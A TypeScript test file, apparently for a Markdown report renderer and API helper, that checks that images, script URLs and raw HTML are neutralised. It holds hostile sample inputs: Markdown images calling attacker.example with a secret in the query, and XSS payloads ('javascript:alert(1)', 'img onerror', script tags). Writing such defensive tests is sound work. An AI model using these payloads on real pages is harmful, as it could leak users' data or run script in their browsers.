import {describe, it, afterEach} from 'node:test';
import {strict as assert} from 'node:assert';
import {createElement} from 'react';
import {renderToStaticMarkup} from 'react-dom/server';
import {ReportMarkdown} from './components/ReportMarkdown';
import {api, jsonBody, REQUEST_HEADER} from './api';

const render = (text: string) => renderToStaticMarkup(createElement(ReportMarkdown, {text}));

describe('report Markdown', () => {
  it('never renders images, so injected answers cannot load outside URLs', () => {
    const html = render('Summary ![chart](https://attacker.example/c.png?d=secret) and ![](https://attacker.example/x)');
    assert.ok(!html.includes('<img'));
    assert.ok(!html.includes('attacker.example'));
    assert.ok(html.includes('[image not loaded: chart]'));
  });

  it('opens links in a new tab without a referrer or opener', () => {
    const html = render('[docs](https://example.com/docs)');
    assert.match(html, /href="https:\/\/example.com\/docs"/);
    assert.match(html, /target="_blank"/);
    assert.match(html, /rel="noopener noreferrer nofollow"/);
    assert.match(html, /referrerPolicy="no-referrer"|referrerpolicy="no-referrer"/);
  });

  it('drops script URLs and shows raw HTML as text', () => {
    const html = render('[click](javascript:alert(1)) <img src=x onerror=alert(1)> <script>alert(1)</script>');
    assert.ok(!html.includes('javascript:'));
    assert.ok(!html.includes('<img') && !html.includes('<script'));
  });

  it('keeps ordinary formatting', () => {
    const html = render('### Summary\n\n* `pricing.py:1` **calls** it\n\n| a | b |\n|---|---|\n| 1 | 2 |');
    assert.ok(html.includes('<h3>Summary</h3>') && html.includes('<code>pricing.py:1</code>') && html.includes('<table>'));
  });
});

describe('API requests', () => {
  const realFetch = globalThis.fetch;
  afterEach(() => { globalThis.fetch = realFetch; });

  it('send the CodeAtlas request header and keep existing headers', async () => {
    const seen: Headers[] = [];
    globalThis.fetch = (async (_url: string, init?: RequestInit) => {
      seen.push(new Headers(init?.headers));
      return new Response('{"ok":true}', {status: 200, headers: {'Content-Type': 'application/json'}});
    }) as typeof fetch;
    await api('/projects/x', {method: 'PATCH', ...jsonBody({name: 'n'})});
    await api('/projects');
    assert.equal(seen[0].get(REQUEST_HEADER), '1');
    assert.equal(seen[0].get('Content-Type'), 'application/json');
    assert.equal(seen[1].get(REQUEST_HEADER), '1');
  });
});
